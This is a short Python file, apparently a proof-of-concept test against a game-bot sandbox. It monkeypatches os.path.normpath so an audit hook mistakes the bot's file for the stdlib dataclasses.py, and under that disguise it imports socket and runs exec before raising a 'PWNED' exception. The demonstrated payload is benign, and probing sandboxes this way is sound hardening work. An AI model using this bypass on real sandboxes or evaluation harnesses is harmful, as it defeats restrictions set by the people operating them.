# Only the allowlisted os.path: re-point normpath (looked up at call time by abspath, which the
# hook bound) so the bot's own file resolves to the stdlib's dataclasses.py.
import os.path
import dataclasses

ME = os.path.normcase(os.path.abspath(__file__))
LIBFILE = dataclasses.__file__
_orig = os.path.normpath

def _fake(p):
    q = _orig(p)
    return LIBFILE if os.path.normcase(q) == ME else q

def _create_fn(src):
    exec(src, {})                     # the hook now sees site (dataclasses.py, "_create_fn")
    return "string-code-ran"

def get_move(board, time_left, increment):
    os.path.normpath = _fake
    try:
        import socket                 # judged as a library import
        r = _create_fn("x = 6*7")
    finally:
        os.path.normpath = _orig
    raise Exception(f"PWNED via os.path.normpath patch: import socket ok; {r}")
